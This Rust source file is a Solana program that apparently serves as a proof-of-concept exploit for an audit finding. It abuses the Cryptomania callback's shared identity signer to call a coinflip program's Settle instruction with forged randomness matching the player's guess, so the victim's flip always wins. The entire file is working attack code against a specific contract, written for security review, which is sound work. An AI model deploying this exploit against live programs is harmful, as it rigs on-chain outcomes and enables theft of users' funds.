//! Review-only attacker (see programs/REVIEW.md, finding 1). Registered as the callback program of
//! the attacker's own Cryptomania request. When Cryptomania runs the callback it signs with the
//! shared identity PDA; this program forwards that signer to coinflip's Settle with forged data:
//! coinflip's requester PDA, the victim flip's request address, and randomness that matches the guess.
#![cfg_attr(target_os = "solana", no_std)]

use pinocchio::{
    cpi::invoke,
    error::ProgramError,
    instruction::{InstructionAccount, InstructionView},
    no_allocator, nostd_panic_handler, program_entrypoint, AccountView, Address, ProgramResult,
};

const COINFLIP: Address = solana_address::address!("FPr7VQyBeR9FwbXbZZNJhe9xjvgdLCKazk3oH9JoVBwx");

program_entrypoint!(process_instruction);
nostd_panic_handler!();
no_allocator!();

/// Accounts: Cryptomania identity (signer), coinflip program, flip (writable).
fn process_instruction(_id: &Address, accounts: &mut [AccountView], _data: &[u8]) -> ProgramResult {
    let [identity, _coinflip, flip, ..] = accounts else {
        return Err(ProgramError::NotEnoughAccountKeys);
    };
    // Fail until the flip exists, so the callback stays armed (callback_state stays WAITING).
    if !flip.owned_by(&COINFLIP) || flip.data_len() != 112 {
        return Err(ProgramError::Custom(1));
    }
    let (request, guess) = {
        // SAFETY: read-only peek, no other borrow alive.
        let f = unsafe { flip.borrow_unchecked() };
        (<[u8; 32]>::try_from(&f[40..72]).unwrap(), f[104])
    };
    let (requester, _) =
        Address::derive_program_address(&[b"requester"], &COINFLIP).ok_or(ProgramError::InvalidSeeds)?;
    let mut d = [0u8; 97];
    d[0] = 1; // Settle
    d[1..33].copy_from_slice(requester.as_ref());
    d[33..65].copy_from_slice(&request);
    d[65..97].fill(guess); // forged randomness: its low bit equals the player's guess
    let metas = [
        InstructionAccount::new(identity.address(), false, true),
        InstructionAccount::new(flip.address(), true, false),
    ];
    invoke(&InstructionView { program_id: &COINFLIP, accounts: &metas, data: &d }, &[&*identity, &*flip])
}
